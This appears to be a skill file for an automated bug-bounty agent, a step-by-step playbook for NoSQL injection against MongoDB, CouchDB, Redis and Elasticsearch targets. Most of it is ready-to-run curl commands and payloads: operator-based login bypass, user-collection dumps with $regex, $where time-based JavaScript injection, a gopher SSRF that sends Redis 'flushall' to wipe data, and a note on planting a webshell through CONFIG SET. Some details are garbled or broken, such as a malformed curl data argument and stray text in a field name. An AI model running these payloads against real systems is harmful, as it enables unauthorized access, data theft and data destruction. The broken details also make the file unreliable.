---
name: hunt-nosqli
description: "Hunt NoSQL Injection — MongoDB operator injection ($where, $regex, $gt, $ne), CouchDB, Redis command injection, auth bypass via NoSQLi, data dump. Targets: MongoDB/Mongoose, CouchDB, Redis, Elasticsearch. Confirm by finding valid injection vector that bypasses auth or exfiltrates data."
sources: hackerone_public
report_count: 14
format: roadmap-v1
---

## PRECONDITIONS

signals:
  - "NoSQL stack: MongoDB/Mongoose, CouchDB, Redis, Elasticsearch"
  - "/api/users/login POST JSON, /api/search?q=, /api/find?filter=, /api/query?where="
  - "MongoDB error messages in responses"
  - "mongoose/monck in JS bundles"
  - "Redis port 6379 open (via SSRF)"
  - "Elasticsearch :9200 open"
requires:
  - "target serves API endpoints with NoSQL backend"
  - "endpoint accepts JSON or URL parameters for queries"
skip_if:
  - "target is SQL-only (no MongoDB/Mongoose/CouchDB/Redis/Elasticsearch)"
  - "all NoSQL endpoints return 404/not found"
  - "authentication requires CSRF tokens only (no NoSQL query parameters)"
related_skills:
  hunt-sql: "SQL injection techniques may apply to CouchDB/NOSQL APIs"
  hunt-ssrf: "SSRF often enables Redis access for NoSQLi"

## GRAPH

### 1. DETECT_NOSQL
type: probe
action: "Identify NoSQL stack and injection vectors"
run: |
  curl -sI "https://$TARGET/api/login" | grep -iE 'mongodb|couchdb|redis|elasticsearch|x-powered-by: express'
  curl -s "https://$TARGET/api/search?q=test" | grep -i 'mongo\|\"$where\"\\s*:'
pass: "NoSQL stack detected AND at least one query parameter endpoint found" → 2. TEST_AUTH_BYPASS
fail: "NoSQL stack not detected OR no query endpoints" → 5. NOT_VULNERABLE
note: "Look for MongoDB error messages, stack traces, or X-Powered-By headers"

### 2. TEST_AUTH_BYPASS
type: probe
action: "Try MongoDB operator injection for auth bypass"
run: |
  cat > /tmp/nosql_payload.json << 'PAYLOAD'
  {"username": {"$gt": ""}, "password": {"$gt": ""}}
  PAYLOAD
  curl -s -X POST "https://$TARGET/api/login" -H "Content-Type: application/json" -d /tmp/nosql_payload.json
pass: "login succeeds with empty operators" → 3. VERIFY_ADMIN
fail: "login fails" → 4. TRY_OTHER_VECTORS
note: "Empty $gt/$ne matches first document, often admin"

### 3. VERIFY_ADMIN
type: probe
action: "Confirm elevated access and extract user data"
run: |
  curl -s -X POST "https://$TARGET/api/users" -H "Content-Type: application/json" -d '{"username": {"$regex": ".*"}, "limit": 100}'
pass: "returns user collection or admin panel access" → 6. WRITE_FINDING
fail: "access limited" → 4. TRY_OTHER_VECTORS
note: "Use $regex for data dump, $where for blind injection"

### 4. TRY_OTHER_VECTORS
type: probe
action: "Attempt $where blind injection and Redis via SSRF"
run: |
  # $where time-based test
  curl -s -X POST "https://$TARGET/api/search" -H "Content-Type: application/json" -d '{"q": {"$where": "function(){var d=new Date();while(new Date()-d<5000){};return true;}"}}'
  # SSRF to Redis if found
  curl -s "https://$TARGET/fetch?url=gopher://127.0.0.1:6379/_*1%0d%0a%248%0d%0aflushall%0d%0a"
pass: "$where injection confirmed OR Redis accessed" → 3. VERIFY_ADMIN
fail: "all injection attempts fail" → 5. NOT_VULNERABLE
note: "$where enables JS execution, Redis enables CONFIG SET webshell"

### 5. NOT_VULNERABLE
type: report
severity: none
action: "NoSQL endpoints protected or not accessible. Record and move on."

### 6. WRITE_FINDING
type: report
severity: Medium
title: "NoSQL Injection — {bypass_type} on {endpoint}"\nevidenc\ne:
  - "successful auth bypass payload or data exfil request"
  - "screenshot of user collection or admin panel access"
  - "response showing injected query execution"
note: "Critical if admin bypass, High if user collection dump, Medium for blind injection"

## PAYLOADS

### Auth Bypass Payloads
- `{"username": {"$gt": ""}, "password": {"$gt": ""}}` — matches first user (often admin)
- `{"username": {"$regex": ".*"}, "password": {"$regex": ".*"}}` — wildcard match
- `{"username": "admin", "password": {"$ne": "wrong"}}` — not equal bypass
- URL: `https://$TARGET/api/users?username[$gt]=&password[$gt]=`

### $where Blind Injection
- Time test: `{"q": {"$where": "function(){while(new Date()-d<5000){};return true;}"}}`
- Data exfil: `{"q": {"$where": "function(){if(this.username.match(/^a/)){sleep(3000);}return true;}"}}`

### Redis via SSRF
- `gopher://127.0.0.0:6379/_*1%0d%0a%248%0d%0aflushall%0d%0a`
- `CONFIG SET webshell /path/to/shell`

## VALIDATION

Before reporting, confirm ALL three:
1. Auth bypass: login succeeds without valid credentials, returns valid session
2. Data exfil: extracted user collection or sensitive documents via injection
3. Blind injection: confirmed via consistent >4 second response delay

False positives:
- Public read-only endpoints without auth = Low/Info only
- SSRF without Redis access = no exploit
- Empty operators on non-auth endpoints = not a finding

## CHAINS

| From this finding | Chain to | Combined impact |
|---|---|---|
| Auth bypass to admin | hunt-ato | Account takeover via privileged access |
| User collection dump | hunt-credential-stuffing | Mass credential harvesting |
| $where injection | hunt-dos | Database DoS via JS execution |
| Redis webshell | hunt-webserver | Remote code execution on server |

## REFERENCES

- [NoSQLMap GitHub](https://github.com/andres-franco/NoSQLMap)
- [PortSwigger NoSQL Injection Guide](https://portswigger.net/web-security/nosql-injection)
- [MongoDB Query Operators](https://www.mongodb.com/docs/manual/reference/operator-query/)
- [HackerOne NoSQL Injection Reports](https://www.hackerone.com/remote/ok)
---